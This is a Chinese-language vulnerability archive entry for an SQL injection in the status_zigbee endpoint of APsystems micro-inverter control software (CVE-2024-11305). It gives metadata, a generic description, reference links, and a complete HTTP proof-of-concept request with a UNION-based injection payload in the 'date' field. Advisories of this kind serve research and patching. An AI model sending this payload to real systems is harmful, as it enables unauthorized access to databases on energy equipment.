---
title: 昱能科技-微型逆变器控制软件 status_zigbee SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 昱能科技微型逆变器控制软件
published: '2024-11-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1f493a9d-aa5f-488b-a471-f526d0980bb9
biupoc_url: https://poc.biu.life/ti/rQ0ceh8Xf9XpNJUWA0sBUgCt59T8a1czrtYTIeMuzd7-U9YuEnpO_lVmBUsAkdhExaGdwWXrU6kcBlfDBiH-mUMNMDN7tAe4myxBObbHsJe5tyhg3rSoHeTC1WfnAJM6iQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2024-11305
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%B5%E5%8A%9B%E7%B3%BB%E7%BB%9F%E6%8E%A7%E5%88%B6%E8%BD%AF%E4%BB%B6/Altenergy%E7%94%B5%E5%8A%9B%E7%B3%BB%E7%BB%9F%E6%8E%A7%E5%88%B6%E8%BD%AF%E4%BB%B6status_zigbee%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://vuldb.com/vuln/284914
- https://pentest-tools.com/vulnerabilities-exploits/altenergy-power-control-software-sql-injection_25823
- https://github.com/advisories/GHSA-w5qm-w7h3-7prh
- https://cve.imfht.com/poc_detail/9897d034b1b00ba86a11e57ca7d22428ae5f6929
- https://elasticninja.com/CVE-2024-11305.html
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2024/CVE-2024-11305.yaml
- https://vuldb.com/?submit.439800
- https://www.incibe.es/index.php/en/incibe-cert/early-warning/vulnerabilities/cve-2024-11305
---

# 昱能科技-微型逆变器控制软件 status_zigbee SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rQ0ceh8Xf9XpNJUWA0sBUgCt59T8a1czrtYTIeMuzd7-U9YuEnpO_lVmBUsAkdhExaGdwWXrU6kcBlfDBiH-mUMNMDN7tAe4myxBObbHsJe5tyhg3rSoHeTC1WfnAJM6iQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：昱能科技微型逆变器控制软件
- **收录日期**：2024-11-21
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /index.php/display/status_zigbee HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

date=2024-11-06%' UNION ALL SELECT 11,CHAR(113)||CHAR(75,101,86,69,115,83,113,89,100,122,121,102,83,83,113,86,84,112,100,103,69,75,80,117,88,109,83,105,89,116,110,120,76,84,73,109,115,100,83,107)||CHAR(113,118,98,98,113),11-- wPIB
```

独立文件：[`pocs/2024/2024_昱能科技-微型逆变器控制软件-status-zigbee-sql注入漏洞.http`](../../pocs/2024/2024_昱能科技-微型逆变器控制软件-status-zigbee-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/1f493a9d-aa5f-488b-a471-f526d0980bb9
- https://nvd.nist.gov/vuln/detail/CVE-2024-11305
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%B5%E5%8A%9B%E7%B3%BB%E7%BB%9F%E6%8E%A7%E5%88%B6%E8%BD%AF%E4%BB%B6/Altenergy%E7%94%B5%E5%8A%9B%E7%B3%BB%E7%BB%9F%E6%8E%A7%E5%88%B6%E8%BD%AF%E4%BB%B6status_zigbee%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://vuldb.com/vuln/284914
- https://pentest-tools.com/vulnerabilities-exploits/altenergy-power-control-software-sql-injection_25823
- https://github.com/advisories/GHSA-w5qm-w7h3-7prh
- https://cve.imfht.com/poc_detail/9897d034b1b00ba86a11e57ca7d22428ae5f6929
- https://elasticninja.com/CVE-2024-11305.html
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2024/CVE-2024-11305.yaml
- https://vuldb.com/?submit.439800
- https://www.incibe.es/index.php/en/incibe-cert/early-warning/vulnerabilities/cve-2024-11305
